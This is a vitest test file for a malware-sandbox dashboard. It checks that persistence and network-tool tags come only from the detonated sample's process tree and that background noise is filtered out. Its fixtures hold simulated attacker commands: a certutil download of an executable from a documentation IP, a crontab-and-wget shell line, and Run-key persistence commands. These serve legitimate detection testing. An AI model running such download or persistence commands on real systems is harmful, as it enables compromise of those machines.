import { describe, expect, it } from 'vitest'
import { behaviourTags } from '#/lib/behaviourTags'
import {
  applyEvents,
  emptyWorkspace,
  importantProc,
  keepTail,
  procRows,
  processTree,
} from '#/lib/liveWorkspace'

// APIARY#4400: the tags come from the detonated sample's own process tree only.
// The events below have the shape guest_telemetry.py writes (origin set by its Scope).
const hello = {
  k: 'hello',
  run: 'run_ab',
  route: 'windows-sandbox',
  sources: { processes: { live: true }, registry: { live: true } },
}
const edge = 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'

describe('behaviour tags from the sample tree (APIARY#4400)', () => {
  it('a benign URL run (the dashboard sign-in page) has no persistence and no network tools', () => {
    const s = applyEvents(emptyWorkspace(), [
      hello,
      // the launcher (tooling), the browser it started (the sample's tree)
      {
        k: 'proc',
        source: 'guest',
        pid: 9020,
        ppid: 1536,
        name: 'powershell.exe',
        exe: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
        cmd: 'powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\s\\Downloads\\open-link.ps1',
        tooling: true,
        origin: 'tooling',
        t: 1,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 2840,
        ppid: 9020,
        name: 'msedge.exe',
        exe: edge,
        cmd: `"${edge}" --user-data-dir=C:\\Users\\s\\AppData\\Local\\Temp\\bp-1 --log-net-log=C:\\Analysis\\Logs\\browser\\netlog.json --new-window https://dashboard.example.org/`,
        origin: 'sample',
        t: 2,
      },
      // Edge's own helpers: ".profile" and "id" are Linux rules, not read on Windows command lines
      {
        k: 'proc',
        source: 'guest',
        pid: 2841,
        ppid: 2840,
        name: 'msedge.exe',
        exe: edge,
        cmd: `"${edge}" --type=utility --utility-sub-type=chrome.mojom.ProfileImport`,
        origin: 'sample',
        t: 2,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 2842,
        ppid: 2840,
        name: 'msedge.exe',
        exe: edge,
        cmd: `"${edge}" --type=renderer --renderer-client-id=6`,
        origin: 'sample',
        t: 2,
      },
      {
        k: 'gnet',
        source: 'guest',
        proto: 'tcp',
        initiated: true,
        src: '10.10.10.2',
        sport: 50000,
        dst: '203.0.113.7',
        dport: 443,
        process: edge,
        pid: 2840,
        origin: 'sample',
        t: 3,
      },
      // Windows' own background: a Run key, a task, a URL on a command line, the sandbox's export
      {
        k: 'proc',
        source: 'guest',
        pid: 4004,
        ppid: 1536,
        name: 'taskhostw.exe',
        exe: 'C:\\Windows\\System32\\taskhostw.exe',
        cmd: 'taskhostw.exe SyncFromCloud',
        origin: 'baseline',
        t: 4,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 7576,
        ppid: 6260,
        name: 'msedgewebview2.exe',
        exe: 'C:\\Program Files (x86)\\Microsoft\\EdgeWebView\\Application\\msedgewebview2.exe',
        cmd: 'msedgewebview2.exe --webview-exe-name=Widgets.exe https://widgets.example/',
        origin: 'baseline',
        t: 4,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 4760,
        ppid: 8156,
        name: 'cvtres.exe',
        exe: 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\cvtres.exe',
        cmd: 'cvtres.exe /NOLOGO',
        tooling: true,
        origin: 'tooling',
        t: 4,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 7316,
        ppid: 3876,
        name: 'wevtutil.exe',
        exe: 'C:\\Windows\\System32\\wevtutil.exe',
        cmd: 'wevtutil.exe epl Microsoft-Windows-Sysmon/Operational C:\\Analysis\\Logs\\sysmon.evtx',
        tooling: true,
        origin: 'tooling',
        t: 5,
      },
      {
        k: 'reg',
        source: 'guest',
        op: 'set',
        key: 'HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive',
        details: 'OneDrive.exe /background',
        process: 'C:\\Program Files (x86)\\Microsoft OneDrive\\OneDrive.exe',
        origin: 'system',
        t: 5,
      },
      {
        k: 'file',
        source: 'guest',
        op: 'create',
        path: 'C:\\Windows\\System32\\Tasks\\OneDrive Standalone Update Task-S-1-5-21',
        process: 'C:\\Windows\\System32\\svchost.exe',
        tooling: true,
        origin: 'tooling',
        t: 5,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 10120,
        ppid: 1536,
        name: 'sc.exe',
        exe: 'C:\\Windows\\System32\\sc.exe',
        cmd: 'sc.exe create pushtoinstall',
        origin: 'system',
        t: 6,
      },
    ])
    const tags = behaviourTags(s, { urlRun: true })
    expect(tags.map((t) => t.label)).not.toContain('persistence')
    expect(tags.map((t) => t.label)).not.toContain('network tools')
    expect(tags.filter((t) => t.finding)).toEqual([])
    expect(tags).toEqual([])
  })

  it('a benign EXE has no persistence and no network tools', () => {
    const exe = 'C:\\Users\\s\\Downloads\\746996de96c471a8.exe'
    const s = applyEvents(emptyWorkspace(), [
      hello,
      {
        k: 'proc',
        source: 'guest',
        pid: 4328,
        ppid: 1536,
        name: '746996de96c471a8.exe',
        exe,
        cmd: `"${exe}"`,
        origin: 'sample',
        t: 1,
      },
      {
        k: 'file',
        source: 'guest',
        op: 'create',
        path: 'C:\\Users\\s\\AppData\\Local\\Programs\\Test\\installed.txt',
        process: exe,
        origin: 'sample',
        t: 2,
      },
      {
        k: 'reg',
        source: 'guest',
        op: 'set',
        key: 'HKU\\S-1\\Software\\ApiaryTest\\Installed',
        details: 'DWORD (0x00000001)',
        process: exe,
        origin: 'sample',
        t: 2,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 9072,
        ppid: 1536,
        name: 'taskhostw.exe',
        exe: 'C:\\Windows\\System32\\taskhostw.exe',
        cmd: 'taskhostw.exe $(Arg0)',
        origin: 'baseline',
        t: 3,
      },
      {
        k: 'reg',
        source: 'guest',
        op: 'set',
        key: 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\SecurityHealth',
        details: 'x',
        process: 'C:\\Windows\\System32\\svchost.exe',
        origin: 'system',
        t: 3,
      },
    ])
    const labels = behaviourTags(s).map((t) => t.label)
    expect(labels).not.toContain('persistence')
    expect(labels).not.toContain('network tools')
  })

  it('the Run-key reboot sample still gets persistence, once, with its icon', () => {
    const exe = 'C:\\Users\\s\\Downloads\\83fbc9b1d450bdf9.exe'
    const s = applyEvents(emptyWorkspace(), [
      hello,
      {
        k: 'proc',
        source: 'guest',
        pid: 9116,
        ppid: 1536,
        name: '83fbc9b1d450bdf9.exe',
        exe,
        cmd: `"${exe}"`,
        origin: 'sample',
        t: 1,
      },
      {
        k: 'reg',
        source: 'guest',
        op: 'set',
        key: 'HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\ApiaryRebootProof',
        details:
          'cmd.exe /c "C:\\Users\\s\\AppData\\Roaming\\ApiaryRebootProof\\after-boot.bat"',
        process: exe,
        origin: 'sample',
        t: 2,
      },
      // boot 2: the Run key's command (the sample's tree: it runs what the sample wrote)
      {
        k: 'proc',
        source: 'guest',
        pid: 9168,
        ppid: 6000,
        name: 'cmd.exe',
        exe: 'C:\\Windows\\System32\\cmd.exe',
        cmd: 'cmd.exe /c "C:\\Users\\s\\AppData\\Roaming\\ApiaryRebootProof\\after-boot.bat" & reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x',
        boot: 2,
        origin: 'sample',
        t: 60,
      },
    ])
    const tags = behaviourTags(s)
    expect(tags.filter((t) => t.label === 'persistence')).toHaveLength(1)
    expect(tags.find((t) => t.label === 'persistence')).toMatchObject({
      indicator: 'persistence',
      finding: true,
      color: 'red',
    })
  })

  it('a network tool in the sample tree is one "network tools" tag, with the icon', () => {
    const s = applyEvents(emptyWorkspace(), [
      hello,
      {
        k: 'proc',
        source: 'guest',
        pid: 5,
        ppid: 1,
        name: 'a.exe',
        exe: 'C:\\Users\\s\\Downloads\\a.exe',
        cmd: 'a.exe',
        origin: 'sample',
        t: 1,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 6,
        ppid: 5,
        name: 'certutil.exe',
        exe: 'C:\\Windows\\System32\\certutil.exe',
        cmd: 'certutil.exe -urlcache -f http://198.51.100.9/x.exe x.exe',
        origin: 'sample',
        t: 2,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 7,
        ppid: 1,
        name: 'curl.exe',
        exe: 'C:\\Windows\\System32\\curl.exe',
        cmd: 'curl.exe https://example.org/',
        origin: 'baseline',
        t: 2,
      },
    ])
    const network = behaviourTags(s).filter((t) => t.key === 'network')
    expect(network).toEqual([
      {
        key: 'network',
        label: 'network tools',
        color: 'orange',
        indicator: 'network',
        finding: true,
      },
    ])
  })

  it('rows without an origin (Linux, older runs) keep the old rule', () => {
    const s = applyEvents(emptyWorkspace(), [
      { k: 'hello', run: 'run_cd', route: 'linux-sandbox', sources: {} },
      {
        k: 'proc',
        pid: 10,
        ppid: 1,
        name: 'sh',
        exe: '/bin/sh',
        cmd: 'sh -c "crontab -l; wget http://x/y"',
        t: 1,
      },
    ])
    const labels = behaviourTags(s).map((t) => t.label)
    expect(labels).toContain('persistence')
    expect(labels).toContain('network tools')
  })
})

describe('Only important (APIARY#4400)', () => {
  it('hides the baseline and the tooling, keeps the sample tree; all stay with the switch off', () => {
    const s = applyEvents(emptyWorkspace(), [
      hello,
      {
        k: 'proc',
        source: 'guest',
        pid: 9020,
        ppid: 1,
        name: 'powershell.exe',
        exe: 'C:\\x\\powershell.exe',
        cmd: 'powershell -File open-link.ps1',
        tooling: true,
        origin: 'tooling',
        t: 1,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 2840,
        ppid: 9020,
        name: 'msedge.exe',
        exe: edge,
        cmd: 'msedge.exe --new-window https://x/',
        origin: 'sample',
        t: 2,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 4004,
        ppid: 1,
        name: 'taskhostw.exe',
        exe: 'C:\\Windows\\System32\\taskhostw.exe',
        cmd: 'taskhostw.exe SyncFromCloud',
        origin: 'baseline',
        t: 3,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 4005,
        ppid: 1,
        name: 'cmd.exe',
        exe: 'C:\\Windows\\System32\\cmd.exe',
        cmd: 'cmd.exe /c whoami',
        origin: 'system',
        t: 3,
      },
    ])
    expect(
      procRows(s)
        .filter(importantProc)
        .map((p) => p.pid),
    ).toEqual([2840, 4005])
    expect(processTree(s, '', true).map((n) => n.proc.pid)).toEqual([
      2840, 4005,
    ])
    expect(
      processTree(s, '', false)
        .map((n) => n.proc.pid)
        .sort(),
    ).toEqual([2840, 4004, 4005, 9020])
  })

  it('a reused process id keeps the earlier process and its origin', () => {
    const s = applyEvents(emptyWorkspace(), [
      hello,
      {
        k: 'proc',
        source: 'guest',
        pid: 9916,
        ppid: 2840,
        name: 'msedge.exe',
        exe: edge,
        cmd: 'msedge.exe --type=utility',
        origin: 'sample',
        t: 1,
      },
      { k: 'proc_exit', source: 'guest', pid: 9916, t: 2 },
      {
        k: 'proc',
        source: 'guest',
        pid: 9916,
        ppid: 1536,
        name: 'taskhostw.exe',
        exe: 'C:\\Windows\\System32\\taskhostw.exe',
        cmd: 'taskhostw.exe SBServicing',
        origin: 'baseline',
        t: 3,
      },
    ])
    const rows = procRows(s)
    expect(rows.map((p) => [p.pid, p.origin])).toEqual([
      [9916, 'sample'],
      [9916, 'baseline'],
    ])
  })

  it('keeps the sample rows when the noise overflows a list', () => {
    const rows = [
      { origin: 'sample', n: 0 },
      ...Array.from({ length: 10 }, (_, i) => ({ origin: 'system', n: i + 1 })),
    ]
    expect(keepTail(rows, 4).map((r) => r.n)).toEqual([0, 8, 9, 10])
  })
})
